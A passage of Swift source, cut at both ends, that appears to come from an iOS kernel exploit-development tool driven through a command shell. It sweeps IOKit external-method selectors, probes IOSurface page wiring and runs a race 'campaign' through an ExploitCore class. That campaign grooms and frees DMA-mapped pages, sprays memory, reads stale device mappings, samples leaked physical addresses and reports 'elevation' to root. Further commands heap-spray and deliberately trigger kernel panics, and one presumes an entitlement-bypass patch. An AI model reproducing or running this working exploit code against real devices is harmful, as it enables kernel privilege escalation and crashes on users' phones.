            (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c)
            (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c)
            (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c)
            (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        /// signed kern_return → unsigned 32-bit hex + common IOKit names
        /// (two's-complement decode, e.g. -0x1ffffd3e → 0xe00002c2).
        func kern(_ k: Int32) -> String {
            let u = UInt32(bitPattern: k)
            switch u {
            case 0: return "0x0(success)"
            case 0xE00002C0: return "0xe00002c0(NoDevice)"
            case 0xE00002C1: return "0xe00002c1(NotPrivileged)"
            case 0xE00002C2: return "0xe00002c2(BadArgument)"
            case 0xE00002C6: return "0xe00002c6(StillOpen)"
            case 0xE00002C7: return "0xe00002c7(Unsupported)"
            default: return "0x" + String(u, radix: 16)
            }
        }
        if dcpwire {
            // Probe whether IOSurface backing pages are wired (like Metal noCopy)
            // or can be freed via madvise(MADV_DONTNEED).  Calls via dlopen so
            // SSHServer.swift needs no IOSurface import.
            guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY)
            else { return "probe -dcpwire: dlopen IOSurface failed\n" }
            typealias CreateFn = @convention(c) (CFDictionary) -> UnsafeMutableRawPointer?
            typealias LockFn   = @convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
            typealias BaseAddrFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer
            typealias AllocSizeFn = @convention(c) (UnsafeMutableRawPointer) -> Int
            guard let pCreate   = dlsym(fwk, "IOSurfaceCreate"),
                  let pLock     = dlsym(fwk, "IOSurfaceLock"),
                  let pUnlock   = dlsym(fwk, "IOSurfaceUnlock"),
                  let pBase     = dlsym(fwk, "IOSurfaceGetBaseAddress"),
                  let pAllocSz  = dlsym(fwk, "IOSurfaceGetAllocSize")
            else { return "probe -dcpwire: dlsym IOSurface symbols missing\n" }
            let createFn  = unsafeBitCast(pCreate,  to: CreateFn.self)
            let lockFn    = unsafeBitCast(pLock,    to: LockFn.self)
            let unlockFn  = unsafeBitCast(pUnlock,  to: LockFn.self)
            let baseFn    = unsafeBitCast(pBase,    to: BaseAddrFn.self)
            let allocSzFn = unsafeBitCast(pAllocSz, to: AllocSizeFn.self)
            let pageSize = 0x4000
            let allocSz  = pageSize * 4
            let props: NSDictionary = [
                "IOSurfaceWidth":          256,
                "IOSurfaceHeight":         1,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfaceAllocSize":      allocSz,
            ]
            guard let surf = createFn(props as CFDictionary) else {
                return "probe -dcpwire: IOSurfaceCreate failed\n"
            }
            _ = lockFn(surf, 0, nil)
            let base = baseFn(surf)
            let sz   = allocSzFn(surf)
            let sentinel: UInt32 = 0xABCDABCD
            for i in stride(from: 0, to: sz, by: 4) {
                (base + i).storeBytes(of: sentinel, as: UInt32.self)
            }
            _ = unlockFn(surf, 0, nil)
            _ = lockFn(surf, 0, nil)
            let va = UInt(bitPattern: base)
            let aligned = va & ~(UInt(pageSize) - 1)
            let madv_rc = madvise(UnsafeMutableRawPointer(bitPattern: aligned)!, sz, 4)
            let readBack = (base).load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            let wired = (readBack == sentinel)
            return String(format: "probe -dcpwire: madvise_rc=%d readBack=0x%08x " +
                          "wiring=%@ surfSz=%d\n",
                          madv_rc, readBack,
                          wired ? "WIRED(madvise-noop)" : "FREE(madvise-worked)", sz)
        }
        if surfoext {
            // Test whether an IOSurface created with kIOSurfaceMemoryRegion
            // (external anon-mmap backing) has its pages wired by IOSurface or
            // whether they remain non-wired (freeable via MADV_FREE_REUSABLE).
            // If pages are NOT wired, external-memory IOSurface + scaler shadow
            // cache gives us a §4B formation path without JPEG ent patches.
            guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY)
            else { return "probe -surfoext: dlopen IOSurface failed\n" }
            typealias CreateFn   = @convention(c) (CFDictionary) -> UnsafeMutableRawPointer?
            typealias LockFn     = @convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
            typealias BaseAddrFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer
            guard let pCreate = dlsym(fwk, "IOSurfaceCreate"),
                  let pLock   = dlsym(fwk, "IOSurfaceLock"),
                  let pUnlock = dlsym(fwk, "IOSurfaceUnlock"),
                  let pBase   = dlsym(fwk, "IOSurfaceGetBaseAddress")
            else { return "probe -surfoext: dlsym IOSurface symbols missing\n" }
            let createFn = unsafeBitCast(pCreate, to: CreateFn.self)
            let lockFn   = unsafeBitCast(pLock,   to: LockFn.self)
            let unlockFn = unsafeBitCast(pUnlock, to: LockFn.self)
            let baseFn   = unsafeBitCast(pBase,   to: BaseAddrFn.self)
            let pageSize = 0x4000
            let mmapSz   = pageSize * 4  // 64 KB anon mmap
            // Allocate anon mmap (plain userspace memory, not IOSurface-owned)
            let mmapPtr = mmap(nil, mmapSz, PROT_READ|PROT_WRITE,
                               MAP_ANON|MAP_PRIVATE, -1, 0)
            guard mmapPtr != MAP_FAILED else {
                return "probe -surfoext: mmap failed errno=\(errno)\n"
            }
            defer { munmap(mmapPtr, mmapSz) }
            let sentinel: UInt32 = 0xBEEFCAFE
            (mmapPtr!).storeBytes(of: sentinel, as: UInt32.self)
            // Create IOSurface with kIOSurfaceMemoryRegion = our mmap VA
            let mmapInt = Int(bitPattern: mmapPtr)
            let props: NSDictionary = [
                "IOSurfaceWidth":           256,
                "IOSurfaceHeight":          1,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfaceAllocSize":       mmapSz,
                "IOSurfaceMemoryRegion":    mmapInt,
            ]
            guard let surf = createFn(props as CFDictionary) else {
                // kIOSurfaceMemoryRegion may not be supported on this iOS version
                return "probe -surfoext: IOSurfaceCreate(MemoryRegion) returned NULL " +
                       "(kIOSurfaceMemoryRegion unsupported or addr not page-aligned)\n"
            }
            // Note: surf leaks (same pattern as dcpwire — probe-only, no leak concern)
            _ = lockFn(surf, 0, nil)
            let surfBase = baseFn(surf)
            let surfSentinel = surfBase.load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            // MADV_FREE_REUSABLE on the anon mmap backing
            let madv_rc = madvise(mmapPtr, mmapSz, MADV_FREE_REUSABLE)
            // CPU readback through the original mmap pointer
            let readBack = mmapPtr!.load(as: UInt32.self)
            // Also read through IOSurface base (same physical pages if not copied)
            _ = lockFn(surf, 0, nil)
            let surfReadBack = surfBase.load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            let wired = (readBack == sentinel)
            return String(format: "probe -surfoext: mmapSentinel=0x%08x " +
                          "surfSentinel=0x%08x madv_rc=%d " +
                          "mmapReadBack=0x%08x surfReadBack=0x%08x " +
                          "wiring=%@ mmapSz=%d\n",
                          sentinel, surfSentinel, madv_rc,
                          readBack, surfReadBack,
                          wired ? "WIRED(madvise-noop)" : "FREE(madvise-worked)",
                          mmapSz)
        }
        if methods {
            // §3.1(c) increment: external-method selector sweep.
            // -mjpeg: exact per-selector shapes decoded from the static
            // IOExternalMethodDispatch2022 table @ kernel 0xfffffff007e2f7f8
            // (reports/jpeg_userclient_audit_24A446.md): 10 selectors, all
            // struct-based; sel8/9 gated on the poweron entitlement bool.
            guard let fScalar = dlsym(kit, "IOConnectCallScalarMethod"),
                  let fStruct = dlsym(kit, "IOConnectCallStructMethod") else {
                return "probe -methods: IOConnectCall* symbols missing via dlsym\n"
            }
            let scalar = unsafeBitCast(fScalar, to: (@convention(c)
                (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                 UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?) -> Int32).self)
            let structM = unsafeBitCast(fStruct, to: (@convention(c)
                (UInt32, UInt32, UnsafeRawPointer?, Int,
                 UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32).self)
            let target = names.isEmpty ? "AppleJPEGDriver" : names[0]
            let connType: UInt32 = names.count > 1 ? UInt32(names[1]) ?? 0 : 0
            var out = ["probe -methods — \(target) type \(connType): external-method sweep 0..<40"]
            guard let dict = ioMatch(target) else { return out.joined(separator: "\n") + "\n" }
            let svc = ioGet(0, dict) // consumes the +1 matching dict
            guard svc != 0 else {
                out.append("  svc=0 (no instance matched)")
                return out.joined(separator: "\n") + "\n"
            }
            var conn: UInt32 = 0
            let k = ioOpen(svc, task, connType, &conn)
            guard k == 0, conn != 0 else {
                out.append("  open t\(connType)=\(kern(k))")
                return out.joined(separator: "\n") + "\n"
            }
            if mjpeg {
                // Exact-shape dispatch against the 10-entry
                // IOExternalMethodDispatch2022 table (kernel 0xfffffff007e2f7f8):
                //   sel0,2,9: no args;  sel1,3: struct 88 in/88 out;
                //   sel4,5: 4096/4096;  sel6,7: 3488/3488 (async-capable);
                //   sel8: 4-byte struct in, no out.  sel8/9 additionally
                //   require the poweron entitlement (uc+0x108 bool).
                // Handlers tail-call into AppleJPEGDriver on this+0xe0;
                // delegate unset => 0xe00002bc (NotOpen).
                let shapes: [(sel: UInt32, stIn: Int, stOut: Int)] = [
                    (0, 0, 0), (1, 88, 88), (2, 0, 0), (3, 88, 88),
                    (4, 4096, 4096), (5, 4096, 4096), (6, 3488, 3488),
                    (7, 3488, 3488), (8, 4, 0), (9, 0, 0)
                ]
                out.append("probe -mjpeg — \(target) type \(connType): exact shapes from dispatch2022 table")
                for sh in shapes {
                    if sh.stIn == 0 && sh.stOut == 0 {
                        var oCnt: UInt32 = 0
                        let ks = scalar(conn, sh.sel, nil, 0, nil, &oCnt)
                        out.append(String(format: "  s%u ()            -> 0x%08x", sh.sel, UInt32(bitPattern: ks)))
                    } else {
                        let inBuf = [UInt8](repeating: 0, count: sh.stIn)
                        var outBuf = [UInt8](repeating: 0, count: max(sh.stOut, 1))
                        var outSize = sh.stOut
                        let kt: Int32
                        if sh.stOut > 0 {
                            kt = structM(conn, sh.sel, inBuf, sh.stIn, &outBuf, &outSize)
                        } else {
                            kt = structM(conn, sh.sel, inBuf, sh.stIn, nil, nil)
                        }
                        out.append(String(format: "  s%u (%d/%d)      -> 0x%08x", sh.sel, sh.stIn, sh.stOut, UInt32(bitPattern: kt)))
                    }
                }
                // Power-on sequence: s8(val=1) to wake hardware, then retry s1/s3 for lock.
                // s8 4-byte input: write UInt32(1) = power-on request.
                out.append("--- power-on sequence ---")
                var pow: UInt32 = 1
                let kpow = withUnsafeBytes(of: &pow) { ptr -> Int32 in
                    structM(conn, 8, ptr.baseAddress!, 4, nil, nil)
                }
                out.append(String(format: "  s8 poweron(1)   -> 0x%08x", UInt32(bitPattern: kpow)))
                // retry s1 and s3 after power-on
                for sh in [(UInt32(1), 88, 88), (UInt32(3), 88, 88)] {
                    let inBuf = [UInt8](repeating: 0, count: sh.1)
                    var outBuf = [UInt8](repeating: 0, count: sh.2)
                    var outSize = sh.2
                    let kr = structM(conn, sh.0, inBuf, sh.1, &outBuf, &outSize)
                    out.append(String(format: "  s%u (%d/%d) post -> 0x%08x", sh.0, sh.1, sh.2, UInt32(bitPattern: kr)))
                }
                _ = ioClose(conn)
                return out.joined(separator: "\n") + "\n"
            }
            out.append("  svc=0x\(String(svc, radix: 16)) open t\(connType)=\(kern(k)) conn=0x\(String(conn, radix: 16))")
            var scalarMap: [String] = []
            var structMap: [String] = []
            // The count/size checks are exact at the MIG layer, so a single
            // shape can't discriminate. Matrix: scalar counts 0..8, struct
            // sizes 32..1024 — per selector, report the FIRST shape that
            // gets past BadArgument (and all distinct codes seen).
            let scalarCounts: [UInt32] = [0, 1, 2, 3, 4, 6, 8]
            let structSizes: [Int] = [32, 64, 96, 128, 160, 192, 256, 320, 384, 512, 768, 1024]
            for sel: UInt32 in 0..<40 {
                var found: [String] = []
                var codes = Set<UInt32>()
                for n in scalarCounts {
                    var inp = [UInt64](repeating: 0, count: Int(n))
                    var o = [UInt64](repeating: 0, count: 4)
                    var oCnt: UInt32 = 4
                    let ks = scalar(conn, sel, &inp, n, &o, &oCnt)
                    codes.insert(UInt32(bitPattern: ks))
                    if UInt32(bitPattern: ks) != 0xE00002C2 {
                        found.append("scalar n\(n) -> \(kern(ks)) outCnt=\(oCnt)")
                    }
                }
                for sz in structSizes {
                    var inBuf = [UInt8](repeating: 0, count: sz)
                    var outBuf = [UInt8](repeating: 0, count: sz)
                    var outSize = sz
                    let kt = structM(conn, sel, &inBuf, sz, &outBuf, &outSize)
                    codes.insert(UInt32(bitPattern: kt))
                    if UInt32(bitPattern: kt) != 0xE00002C2 {
                        found.append("struct \(sz) -> \(kern(kt)) outSize=\(outSize)")
                    }
                }
                if found.isEmpty {
                    scalarMap.append("s\(sel): all-BadArgument")
                } else {
                    scalarMap.append("s\(sel): " + found.joined(separator: "; "))
                }
                structMap.append("s\(sel) codes: " +
                    codes.map { "0x" + String($0, radix: 16) }.sorted().joined(separator: ","))
            }
            _ = ioClose(conn)
            out.append("(per selector: first shape past BadArgument, else all-BadArgument)")
            out += scalarMap
            return out.joined(separator: "\n") + "\n"
        }
        var lines = [sweep
            ? "probe — open-type sweep 0-7 from this container (task 0x" +
              String(task, radix: 16) + "; 0x0(success) names the real client type)"
            : "probe — IOKit reachability from this container (task 0x" +
              String(task, radix: 16) + ", open type 0, 0x0 = success)"]
        for name in candidates {
            let pad = name.padding(toLength: 24, withPad: " ", startingAt: 0)
            guard let dict = ioMatch(name) else {
                lines.append("  \(pad) matching-dict failed")
                continue
            }
            let svc = ioGet(0, dict) // consumes the +1 matching dict
            guard svc != 0 else {
                lines.append("  \(pad) svc=0 (no instance matched)")
                continue
            }
            if sweep {
                var tokens: [String] = []
                for t: UInt32 in 0..<8 {
                    var conn: UInt32 = 0
                    let k = ioOpen(svc, task, t, &conn)
                    if k == 0 && conn != 0 { _ = ioClose(conn) }
                    tokens.append("t\(t)=\(kern(k))")
                }
                lines.append("  \(pad) svc=0x\(String(svc, radix: 16)) " +
                             tokens.joined(separator: " "))
            } else {
                var conn: UInt32 = 0
                let kopen = ioOpen(svc, task, 0, &conn)
                var closeTxt = "n/a"
                if conn != 0 {
                    closeTxt = "0x" + String(ioClose(conn), radix: 16)
                }
                lines.append("  \(pad) svc=0x\(String(svc, radix: 16)) " +
                             "open=\(kern(kopen)) close=\(closeTxt)")
            }
        }
        lines.append("(read-only: matched services were only opened and closed)")
        return lines.joined(separator: "\n") + "\n"
    }

    /// §4C/§6 — first authorized device swing at the race: run the
    /// exploit-core campaign with a REAL DMA client — AVEDmaClient
    /// (VideoToolbox RequireHardware decode through dart-avd) when its
    /// preflight passes, else the modeled app-mmap-churn fallback
    /// (hardware_measurement stays false there by construction). Results
    /// are reported verbatim, hits or misses; a pte verdict is a window
    /// observation, never a demonstrated bypass (§4E not implemented).
    private func cmdRace(args: [String]) -> String {
        let iterations = args.first.flatMap { Int($0) } ?? 6
        let rounds = args.dropFirst().first.flatMap { Int($0) } ?? 2
        var mode = args.dropFirst(2).first ?? "classic"
        let mtlModes = ["metal", "pressure", "pressureios", "noCopy", "maphold", "iosurface"]
        let dcpModes = ["dcp", "dcp-register"]
        let scalerModes = ["scaler", "iosurfacc"]
        let allModes = ["classic", "purgeable", "volatile", "poolflush", "pref",
                        "metal", "pressure", "pressureios", "noCopy", "maphold", "iosurface",
                        "dcp", "dcp-register", "scaler", "iosurfacc"]
        if !allModes.contains(mode) { mode = "noCopy" }
        // Optional numeric levers: `race IT RD MODE [BUFFER_PAGES] [SPRAY_ZONES]`
        let opts = Array(args.dropFirst(3))
        let widePages = opts.first.flatMap { Int($0) } ?? 0
        let sprayZones = opts.dropFirst().first.flatMap { Int($0) } ?? 0
        var lines = ["race — §4C/§6 campaign on-device " +
                     "(iterations \(iterations), rounds \(rounds), mode \(mode))"]
        lines.append("  trace file: \(RaceTrace.path())")
        if mode == "noCopy" {
            lines.append("  ⚠️ noCopy = the §4B munmap arm: freeGroom() munmaps the pages")
            lines.append("     backing the bytesNoCopy buffer (the release the arm always")
            lines.append("     intended — MADV_DONTNEED was a silent no-op that released")
            lines.append("     nothing [O madvprobe 2026-10-28]), then the GPU fires through")
            lines.append("     the surviving dart-sgx mapping. The CPU post-fire diagnostic of")
            lines.append("     src is skipped by construction (its pages are gone).")
        }
        let client: DmaClient
        if scalerModes.contains(mode) {
            let sc = IOSurfaceAcceleratorClient()
            do {
                try sc.preflight()
                let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
                let ph = try sc.capture(tag: probeTag)
                try sc.freeGroom(ph)
                _ = try sc.fireRead(ph)
                sc.flush()
                client = sc
                lines.append("  fire path: dart-scaler/IOSurfaceAccelerator — " +
                             "preflight OK (shadow-cache TTL ~2 s window)")
            } catch {
                client = AppDmaClient()
                lines.append("  fire path: app-mmap-churn (scaler preflight failed: \(error))")
            }
        } else if dcpModes.contains(mode) {
            let dcp = DCPDisplayClient()
            dcp.formationMode = "register"
            do {
                let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
                let probeHandle = try dcp.capture(tag: probeTag)
                try dcp.freeGroom(probeHandle)
                _ = try dcp.fireRead(probeHandle)
                dcp.flush()
                client = dcp
                lines.append("  fire path: iomobilefb-dcp — preflight OK (vsync TLBI window)")
            } catch {
                client = AppDmaClient()
                lines.append("  fire path: app-mmap-churn (DCP preflight failed: \(error))")
            }
        } else if mtlModes.contains(mode) {
            let mtl = MTLBlitClient()
            if mode == "pressure" {
                mtl.formationMode = "pressure"
                mtl.bufferLen = Core.pageSize * 8
                mtl.churnPasses = 16
                mtl.pressureMB = 0
            } else if mode == "pressureios" {
                mtl.formationMode = "pressureios"
                mtl.churnPasses = 16
                mtl.pressureMB = 0
            } else if mode == "noCopy" {
                mtl.formationMode = "noCopy"
                mtl.churnPasses = 8
                // Widening the noCopy buffer multiplies the number of candidate
                // frames the device has a stale mapping to, and the spray width
                // sets P(the freed frame comes back as a PT page). Both are
                // evidence levers, not magic: the run reports what was found.
                if widePages > 0 { mtl.bufferLen = widePages * Core.pageSize }
                // Measured on 2026-10-28: the sparse-VA spray (one 8MB zone each)
                // reaches 882 zones (~7 GB) before the user address space is
                // exhausted, and the next allocation traps in Foundation. Clamp
                // below that: widening this lever further needs a free-list
                // draining strategy, not more VA reservation.
                if sprayZones > 0 {
                    mtl.churnSprays = min(sprayZones, MTLBlitClient.maxSprayZones)
                    if sprayZones > MTLBlitClient.maxSprayZones {
                        lines.append("  (spray clamped \(sprayZones) → " +
                                     "\(MTLBlitClient.maxSprayZones): user VA ceiling " +
                                     "measured at ~882 zones x 8MB)")
                    }
                }
                lines.append("  noCopy settings: \(mtl.bufferLen / Core.pageSize) candidate " +
                             "frame(s), churnSprays=\(mtl.churnSprays)")
            } else if mode == "maphold" {
                mtl.formationMode = "maphold"
                mtl.churnPasses = 4; mtl.churnPages = 64
            }
            do {
                let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
                RaceTrace.trace("preflight begin mode=\(mtl.formationMode)")
                try mtl.capture(tag: probeTag)
                RaceTrace.trace("capture ok")
                try mtl.freeGroom(CoreHandle(tag: probeTag, snapshot: Data()))
                RaceTrace.trace("freeGroom ok")
                try _ = mtl.fireRead(CoreHandle(tag: probeTag, snapshot: Data()))
                RaceTrace.trace("fireRead ok")
                mtl.flush()
                client = mtl
                lines.append("  fire path: metal-blit-agx — preflight OK (prime blit + formation \(mtl.formationMode) + fire)")
            } catch {
                RaceTrace.trace("preflight failed: \(error)")
                client = AppDmaClient()
                lines.append("  fire path: app-mmap-churn (MTL preflight failed: \(error))")
            }
        } else {
            do {
                let ave = AVEDmaClient()
                ave.formationMode = mode
                if mode == "poolflush" || mode == "pref" {
                    // Heavier §4B: more PT-page churn between the real
                    // release and the fire (VA-reuse stale-TLB window).
                    ave.churnPasses = 16
                }
                try ave.preflight()
                client = ave
                lines.append("  fire path: videotoolbox-avedecode (RequireHardware) — preflight OK" +
                             (mode == "classic" ? "" : " + formation mode \(mode)"))
            } catch {
                client = AppDmaClient()
                lines.append("  fire path: app-mmap-churn (AVE preflight failed: \(error))")
            }
        }
        let t0 = Date()
        do {
            let core = ExploitCore(client: client)
            let (out, report) = try core.campaign(iterations: iterations, rounds: rounds)
            lines.append(contentsOf: out.map { "  " + $0 })
            if !client.formationLog.isEmpty {
                let groomSteps = client.formationLog.filter { !$0.hasPrefix("out=") && !$0.hasPrefix("tag-hits=") }
                let decodes = client.formationLog.filter { $0.hasPrefix("out=") }
                let same = decodes.filter { $0.contains("out==canaryBuf") }.count
                if let first = groomSteps.first {
                    lines.append("  formation[0]: \(first)")
                }
                let uniq = Set(groomSteps)
                if uniq.count <= 3 {
                    lines.append("  formation: \(uniq.sorted().joined(separator: " | "))")
                }
                lines.append("  formation totals: groom-observed \(groomSteps.count)/\(client.formationLog.count); " +
                             "readout \(decodes.count) (decode reused canary buffer \(same))")
            }
            if let ave = client as? AVEDmaClient, ave.tagTrials > 0 {
                lines.append("  reference-read probe: tag-hits \(ave.tagHitTotal) across \(ave.tagTrials) fire decodes" +
                             " (canary visible in P-frame output = device re-read the reference pages)")
            }
            if let mtl = client as? MTLBlitClient {
                let pageCount = max(mtl.bufferLen / Core.pageSize, 1)
                lines.append("  §4D wide readback: \(mtl.structuredPageTotal) structured page(s) " +
                             "total; peak \(mtl.bestStructuredPages)/\(pageCount) in one trial")
                lines.append("     " + (mtl.pageTrialLog.last ?? "no per-page data"))
                if !mtl.observedPaSample.isEmpty {
                    lines.append("     PA leak sample: " +
                                 mtl.observedPaSample.prefix(4).joined(separator: " "))
                }
            }
            if let trace = try? String(contentsOfFile: RaceTrace.path(), encoding: .utf8) {
                let tail = trace.split(separator: "\n").suffix(8)
                lines.append(contentsOf: tail.map { "  trace: \($0)" })
            }
            lines.append(String(format: "  wall: %.1fs", Date().timeIntervalSince(t0)))
            // Fire hit/root callbacks so the UI lights up.
            let raceHits = (report["results"] as? [String: [String: Any]] ?? [:])
                .values.compactMap { $0["hits"] as? Int }.reduce(0, +)
            if raceHits > 0, let cb = onHit {
                DispatchQueue.main.async { cb(raceHits) }
            }
            if let ea = report["elevation_attempts"] as? [[String: Any]],
               ea.contains(where: { ($0["elevated"] as? Bool) == true }),
               let cb = onRoot {
                DispatchQueue.main.async { cb() }
            }
            if let j = try? JSONSerialization.data(withJSONObject: report,
                                                   options: [.sortedKeys]),
               let s = String(data: j, encoding: .utf8) {
                lines.append("  report json: \(s)")
            }
        } catch let e as CoreError {
            lines.append("  core failed: \(e.message)")
        } catch {
            lines.append("  core failed: \(error)")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // ave probe              — N=16463 boundary check (non-destructive)
    // ave fire N             — fire with N layers (N >= 16464 panics) [operator go-ahead]
    // ave fire N encode      — fire after encoding one frame (pools live → partial-ptr path)
    // ave spray [COUNT] [N]  — heap-spray COUNT sessions then fire with N
    private func cmdAVE(args: [String]) -> String {
        let writer = AVEKernelWriter()
        let sub = args.first ?? "probe"
        var lines: [String] = []

        switch sub {
        case "probe":
            let (clean, prepOK, log) = writer.probe()
            lines = log
            lines.append(clean && prepOK
                ? "ave probe: CONFIRMED — AppleAVE2 913.43.1 boundary holds [O]"
                : "ave probe: unexpected result (clean=\(clean) prepOK=\(prepOK))")

        case "fire":
            let n = args.count > 1 ? (Int64(args[1]) ?? 16463) : 16463
            let encode = args.count > 2 && args[2] == "encode"
            lines.append("ave fire: N=\(n) encode=\(encode)")
            if n >= 16464 {
                lines.append("⚠️  N >= 16464 — WILL KERNEL PANIC if bug present on this build")
                lines.append("    firing under operator go-ahead...")
            }
            lines.append(contentsOf: writer.fire(n: n, encode: encode))

        case "spray":
            let count = args.count > 1 ? (Int(args[1]) ?? 32) : 32
            let n     = args.count > 2 ? (Int64(args[2]) ?? 16463) : 16463
            lines.append("ave spray: count=\(count) N=\(n)")
            lines.append(contentsOf: writer.sprayFire(sprayCount: count, n: n))

        default:
            lines = [
                "usage:",
                "  ave probe              — N=16463 boundary check (non-destructive)",
                "  ave fire N [encode]    — fire with N temporal layers (N >= 16464 PANICS)",
                "  ave spray [COUNT] [N]  — heap-spray COUNT sessions then fire",
            ]
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - jpeg command (requires stage C JPEG entitlement bypass patch)
    // Runs probe -mjpeg to verify s8/s9 poweron selectors now succeed, then
    // attempts a real startEncoder submission with a canary-tagged 88-byte struct.
    //
    // Before stage C patch: s8 → 0xe00002bc kIOReturnError (poweron bool=0)
    // After  stage C patch: s8 → success or 0xe00002cc (gate busy = session open needed)
    private func cmdJPEG(args: [String]) -> String {
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "jpeg: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fSM    = dlsym(kit, "IOConnectCallStructMethod") else {
            return "jpeg: dlsym IOKit symbols missing\n"
        }
        let ioMatch  = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet    = unsafeBitCast(fGet,   to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen   = unsafeBitCast(fOpen,  to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose  = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task     = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias SMFn = @convention(c) (UInt32, UInt32, UnsafeRawPointer?, Int, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let structM  = unsafeBitCast(fSM,    to: SMFn.self)
        guard let dict = ioMatch("AppleJPEGDriver") else { return "jpeg: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict)
        guard svc != 0 else { return "jpeg: AppleJPEGDriver not found\n" }
        var conn: UInt32 = 0
        let ko = ioOpen(svc, task, 0, &conn)
        var lines = [String(format: "jpeg: IOServiceOpen(t=0) kr=0x%08x conn=0x%x", UInt32(bitPattern: ko), conn)]
        guard ko == 0 && conn != 0 else { return lines.joined(separator: "\n") + "\n" }
        defer { _ = ioClose(conn) }

        // s8: 4-byte poweron — gated on entitlement bool [uc+0x108]
        // Before patch → 0xe00002bc; after patch → 0xe00002cc or 0x0
        var pow: UInt32 = 1
        let ks8 = withUnsafeBytes(of: &pow) { p -> Int32 in structM(conn, 8, p.baseAddress!, 4, nil, nil) }
        lines.append(String(format: "jpeg: s8 poweron(1)  → 0x%08x", UInt32(bitPattern: ks8)))

        // s9: no-args, also ent-gated
        var oSz: Int = 0
        let ks9 = structM(conn, 9, nil, 0, nil, &oSz)
        lines.append(String(format: "jpeg: s9 ()          → 0x%08x", UInt32(bitPattern: ks9)))

        // s0: no-args, no ent gate — reference baseline
        oSz = 0
        let ks0 = structM(conn, 0, nil, 0, nil, &oSz)
        lines.append(String(format: "jpeg: s0 ()          → 0x%08x (no ent gate, baseline)", UInt32(bitPattern: ks0)))

        // s1/s3 (startEncoder, 88/88) with canary header
        let canaryBytes: [UInt8] = [UInt8](Core.canaryPrefix) + [0x4A, 0x50, 0x47, 0x00]
        var inBuf  = [UInt8](repeating: 0, count: 88)
        var outBuf = [UInt8](repeating: 0, count: 88)
        inBuf.replaceSubrange(0..<min(canaryBytes.count, 88), with: canaryBytes)
        for sel: UInt32 in [1, 3] {
            var sz = 88
            let kr = structM(conn, sel, inBuf, 88, &outBuf, &sz)
            let outHit = !outBuf.prefix(canaryBytes.count).elementsEqual(canaryBytes)
                      && outBuf.contains(where: { canaryBytes.contains($0) })
            lines.append(String(format: "jpeg: s%u (88/88)    → 0x%08x canaryInOut=%d", sel, UInt32(bitPattern: kr), outHit ? 1 : 0))
        }
        lines.append("jpeg: 0xe00002bc kIOReturnError (ent-gate bit clear / delegate NULL), " +
                     "0xe00002cc CannotLock, 0xe00002c1 NotPrivileged")
        lines.append("jpeg: kIOReturnNotOpen is 0xe00002cd — 0x2bc is NOT that; it is the " +
                     "thunk's delegate/gate rejection")
        lines.append("jpeg: s8→0xe00002bc means the ent patch is NOT applied; " +
                     "s8→CannotLock/success means the gate action was reached")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - bgrace command (backgrounding purgeable-reclaim path, §4B(a))
    // Tests whether iOS reclaims purgeable anonymous pages under memory pressure
    // while a DART mapping survives (Variant W window in 27.0.1).
    //
    // NOTE: a synchronous DMA client's IOKit::prepare() re-faults the pages it
    // is handed at submission time, so this probe only observes a stale DART
    // mapping when the driver *kept* the translation across the reclaim — which
    // is exactly what the s1-acquire step below (added 2026-10-28) sets up, and
    // it is why the reclaim now happens AFTER the mapping is taken. Without the
    // acquire step every run reclaimed a page the device had never been shown,
    // so `staleHits` could never be nonzero by construction. For full
    // attribution (baseline content class, re-prepared vs stale classification,
    // per-trial codes) use `jrace` instead.
    private func cmdBGRace(args: [String]) -> String {
        let iters = Int(args.first ?? "4") ?? 4
        let pressureMB = 256
        var lines = ["bgrace: §4B(a) DONTNEED-reclaim + stale-DART probe — \(iters) iter(s)"]

        // IOKit plumbing (same pattern as cmdProbe)
